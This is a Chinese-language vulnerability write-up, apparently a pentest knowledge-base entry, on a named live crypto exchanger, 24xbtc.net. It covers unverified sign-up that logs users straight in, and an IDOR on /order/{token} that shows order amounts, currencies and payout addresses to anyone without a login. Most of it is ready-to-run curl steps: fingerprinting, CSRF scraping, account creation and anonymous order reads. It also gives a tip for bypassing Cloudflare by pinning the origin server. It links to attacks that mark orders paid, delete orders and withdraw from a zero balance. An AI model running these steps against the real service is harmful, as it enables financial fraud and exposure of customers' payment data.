# 24xbtc.net（Yii2 换汇所）注册即登录 + /order/{token} 匿名读取全量订单

## 一句话

`POST /register` 不要求邮箱验证，提交即 302 直落 `/referral` 并持有 `_identity-site` 登录态（注册即登录）。登录后用户中心只有 `/settings`、`/withdrawal`、`/referral` 三项，**没有订单列表/地址簿/API key 页**，订单唯一入口是直链 `/order/{token}`。该路由只按 URL 里的 token 查表，**不校验登录态、不校验会话归属**：完全无 Cookie 的匿名 GET 返回 200 完整订单页，暴露数字订单号、兑换方向、金额、币种与收款地址。token 为 10 位 base64url 随机串，与数字订单号解耦且不可枚举（`/order/1` 等全 404），因此这是「token 即凭证」的读侧 IDOR，前置条件是 token 泄露（分享链接、客服转发、Referer、访问日志、邮件/聊天记录）。

## 前置条件

- 目标可访问，`/register`、`/login` 正常返回 200；`/gii`、`/debug` 返回 403（Yii2 模块存在但受限，可作指纹）。
- 一个任意格式邮箱即可（**不需要能收信**），注册无邮箱验证门禁。
- 一个真实订单 token：`/^[A-Za-z0-9_-]{10}$/`（base64url 字符集）；来源见上，不可枚举，不要试图爆破。
- 建议 `curl -sk --noproxy '*'` 直连；Cloudflare 质询/改写时用 `--resolve <domain>:443:<origin_ip>` 钉源站（见 kb#28247）。
- 串行请求，不做批量。

## 复现步骤

### 0) 指纹（Yii2 + 受限模块）

```bash
H='https://<exchange_host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/register %{http_code}\n' "$H/register"
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/login %{http_code}\n'    "$H/login"
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/gii %{http_code}\n'      "$H/gii"     # 期望 403
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '/debug %{http_code}\n'    "$H/debug"   # 期望 403
```

### 1) 取注册页与 CSRF

```bash
J='ck_reg.txt'
curl -sk --noproxy '*' -A "$UA" -c "$J" "$H/register" -o reg.html
CSRF=$(grep -oE 'name="_csrf-site"[^>]*value="[^"]+"' reg.html | head -1 | sed 's/.*value="//;s/"//')
echo "csrf=$CSRF"
# 表单字段名（Yii2 RegisterForm）：login / email / password / repeat_password / service_rules
grep -oE 'name="RegisterForm\[[^]]+\]"' reg.html | sort -u
```

### 2) 注册即登录（无邮箱验证）

```bash
L="qa$(date +%s)x"
curl -sk --noproxy '*' -A "$UA" -b "$J" -c "$J" -D - -o /dev/null \
  -X POST "$H/register" \
  --data-urlencode "_csrf-site=$CSRF" \
  --data-urlencode "RegisterForm[login]=$L" \
  --data-urlencode "RegisterForm[email]=$L@example.com" \
  --data-urlencode "RegisterForm[password]=Zx9!$L" \
  --data-urlencode "RegisterForm[repeat_password]=Zx9!$L" \
  --data-urlencode "RegisterForm[service_rules]=1"
# 期望：HTTP/2 302，Location: $H/referral
#        Set-Cookie: _identity-site=...（后续请求即为登录态）
#        无「请验证邮箱」中间页、无验证邮件
```

### 3) 用户中心面（确认无订单列表页）

```bash
for p in /settings /withdrawal /referral /orders /order; do
  printf '%-12s ' "$p"; curl -sk --noproxy '*' -A "$UA" -b "$J" -o /dev/null -w '%{http_code} %{size_download}\n' "$H$p"
done
# 期望：/settings /withdrawal /referral = 200（登录态）；无任何订单列表/地址簿/API key 管理页
```

### 4) 核心判据：全新无 Cookie 会话匿名读单

```bash
TOKEN='<10位base64url订单token>'
curl -sk --noproxy '*' -A "$UA" -D hdr.txt "$H/order/$TOKEN" -o anon_order.html
grep -iE '^(HTTP|content-length)' hdr.txt
grep -oE '<title>[^<]*</title>' anon_order.html          # 期望 <title>Заявка: <数字订单号></title>
grep -oE 'og:url[^>]*' anon_order.html                    # 期望 .../order/$TOKEN
# 页面内应含：兑换方向（give/receive 币种）、金额、收款地址（реквизиты）
```

### 5) 阳性对照：登录态读同一 token

```bash
curl -sk --noproxy '*' -A "$UA" -b "$J" "$H/order/$TOKEN" -o login_order.html
md5sum anon_order.html login_order.html
# 期望：两者订单主体内容一致（页面可能因会话渲染尾部差异，但订单字段必须相同）
```

### 6) 枚举阴性对照（必须做，否则结论不可信）

```bash
for t in 1 2 100 12345 AAAAAAAAAA YYYYYYYYYY 0000000000; do
  printf '/order/%-10s ' "$t"; curl -sk --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$H/order/$t"
done
# 期望：全部 404，且错误页字节数一致（24xbtc 实测 27675 / 27711B 级）
```

## 判据

1. 注册请求 302 直落 `/referral` 且下发 `_identity-site`，无邮箱验证中间页 ⇒ 注册即登录。
2. **完全无 Cookie**（新 jar 或不带 `-b`）的 `GET /order/{token}` 返回 200，页面内含数字订单号、兑换方向、金额、收款地址 ⇒ 登录校验与归属校验均缺失。
3. 同一 token 在匿名态与登录态返回同一订单主体 ⇒ 数据与登录态解耦，「token 即凭证」。
4. 数字自增（1/2/100/12345）与格式猜测（全 A/全 Y/全 0）全 404 且错误页同构 ⇒ token 不可枚举，必须先有 token 泄露才能利用。
5. 登录态用户中心无订单列表 ⇒ 站内不存在「按用户列出订单」的入口，泄露面只能来自链接外流（客服转发、Referer、日志、通知邮件）。

## 失败时的常见原因

1. **没先 GET `/register` 取 `_csrf-site`** → POST 400（Yii2 CSRF 拦截）；CSRF 与 Cookie 必须同一会话。
2. 漏传 `RegisterForm[service_rules]=1` → 表单校验失败，不建号。
3. **只测数字 id 就判「不存在越权」**：该站订单路由是 token 路由，数字 id 必然 404，必须先取得真实 token。
4. token 大小写敏感、必须原样；截断或重复 URL 编码 → 404。
5. 订单已删除/过期 → 404（写侧 `remove` 可删单，见 kb#28263）。
6. 走平台 mitm 代理或 Cloudflare 质询 → 响应改写/TLS EOF 的假阴性；`--noproxy '*'`，必要时 `--resolve` 钉源站。
7. 误以为「必须登录才能看订单」：务必用全新无 Cookie 会话复测，不要复用注册后的 jar。

## 影响

- 任何拿到订单链接的第三方（客服转发、聊天记录、Referer 外泄、访问日志、邮件）无需账号即可读取订单金额、币种、兑换方向、收款地址与数字订单号，属订单 PII/资金信息泄露。
- 与同站写侧串联：`/order/{token}` 同时是 `i-paid` / `remove` 的状态写入口（kb#28263），读侧拿到 token 即可继续匿名改状态或删单，直接驱动资金下发链路。
- 注册无邮箱验证 ⇒ 可无限造号（一次性邮箱即可），为探测、占位、弱凭据验证提供低成本账号面，且账号本身与订单无绑定关系，进一步说明订单未做归属建模。

## 修复建议

- `/order/{token}` 增加登录校验 + 订单归属校验（token 必须与当前会话用户绑定），或改为一次性签名链接并设有效期。
- 注册流程补邮箱验证门禁，验证前不签发完整会话。
- 用户中心补订单列表并按当前用户过滤，避免只能用外链访问订单。
- 订单 token 与数字订单号解耦本身没问题（防枚举），但不能替代授权。

## 关联

- 同站写侧（i-paid 置已付款 / remove 删单，critical）：kb#28263
- 同站 save-bid 最小额绕过：kb#28260
- 同站提现零余额绕过：kb#28268
- Cloudflare 源站直连：kb#28247；源站 22/3306 暴露：kb#28248
- 检索词：24xbtc、Yii2、register、_identity-site、注册即登录、/order/{token}、IDOR、BOLA、订单归属、обменник、换汇所、订单泄露、token 不可枚举